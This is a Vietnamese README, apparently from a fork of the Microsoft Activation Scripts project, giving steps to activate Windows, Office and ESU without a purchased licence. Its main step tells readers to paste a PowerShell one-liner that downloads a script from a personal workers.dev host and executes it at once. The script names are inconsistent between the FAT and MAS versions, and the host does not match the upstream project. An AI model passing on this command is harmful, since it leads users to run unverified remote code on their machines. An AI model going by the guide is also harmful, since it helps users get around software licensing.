## Cách kích hoạt Windows / Office / Bản cập nhật bảo mật mở rộng (ESU)?

### Cách 1 - PowerShell ❤️

1. Nhấp vào **Menu Start**, gõ `PowerShell` và mở ứng dụng.
2. Sao chép và dán đoạn mã bên dưới rồi nhấn **Enter.**
* Dành cho **Windows 8.1, 10 và 11**:
```
irm https://tight-fire-1de7.quyen267.workers.dev/mas | iex

```


Nếu lệnh trên bị chặn (bởi nhà mạng/DNS), hãy thử lệnh này (yêu cầu Windows 10 hoặc 11 đã cập nhật):
```
iex (curl.exe -s --doh-url https://1.1.1.1/dns-query https://tight-fire-1de7.quyen267.workers.dev/mas | Out-String)

```





* **Script không khởi chạy được? Hãy dùng Cách 2 bên dưới.**

3. Trong menu xuất hiện, bấm phím số tương ứng với một trong các tùy chọn màu **Xanh lá (Green)**.

---

### Cách 2 - Phương pháp truyền thống (Windows Vista trở lên)

1. Tải về script:
* **[FAT_AIO.cmd](https://dev.azure.com/massgrave/Microsoft-Activation-Scripts/_apis/git/repositories/Microsoft-Activation-Scripts/items?path=/FAT/All-In-One-Version-KL/FAT_AIO.cmd&download=true)** (File script trực tiếp)
* **[FAT_AIO.zip](https://dev.azure.com/massgrave/Microsoft-Activation-Scripts/_apis/git/repositories/Microsoft-Activation-Scripts/items?$format=zip)** (Dành cho trường hợp trình duyệt chặn file script trực tiếp)


2. Chạy file `FAT_AIO.cmd`.
3. Trong menu xuất hiện, bấm phím số tương ứng với một trong các tùy chọn màu **Xanh lá (Green)**.

---

> [!TIP]
> * Một số nhà mạng/nhà cung cấp DNS chặn quyền truy cập vào các tên miền của chúng tôi. Bạn có thể vượt qua bằng cách bật [DNS-over-HTTPS (DoH)](https://developers.cloudflare.com/1.1.1.1/encryption/dns-over-https/encrypted-dns-browsers/) trong trình duyệt.
> * **Gặp sự cố?** Truy cập [trang xử lý sự cố](https://tight-fire-1de7.quyen267.workers.dev/troubleshoot) hoặc tạo phản ánh sự cố (issue) trên [GitHub](https://github.com/Quyen/Microsoft-Activation-Scripts/issues).
> 
> 

> [!NOTE]
> * Lệnh `irm` trong PowerShell sẽ tải về một script từ URL được chỉ định, và lệnh `iex` sẽ thực thi nó.
> * Luôn kiểm tra kỹ URL trước khi chạy lệnh và xác minh nguồn đáng tin cậy khi tải file về thủ công.
> * Cảnh giác với các bên thứ ba phát tán mã độc giả mạo FAT bằng cách thay đổi URL trong lệnh PowerShell.
> 
> 

---

---

## Tự động cập nhật

- Bản MAS trong repo này đã được nâng lên **v3.14** (đồng bộ từ [massgravel/Microsoft-Activation-Scripts](https://github.com/massgravel/Microsoft-Activation-Scripts)).
- Workflow [`.github/workflows/sync-mas.yml`](.github/workflows/sync-mas.yml) kiểm tra upstream **mỗi 30 phút** và tự động commit/push khi upstream có bản mới, nên tool tải `MAS_AIO.cmd` từ repo này luôn dùng bản mới nhất mà không cần sửa gì thêm.
- Có thể chạy thủ công bất cứ lúc nào: tab **Actions** → **Auto-update MAS from upstream** → **Run workflow**.
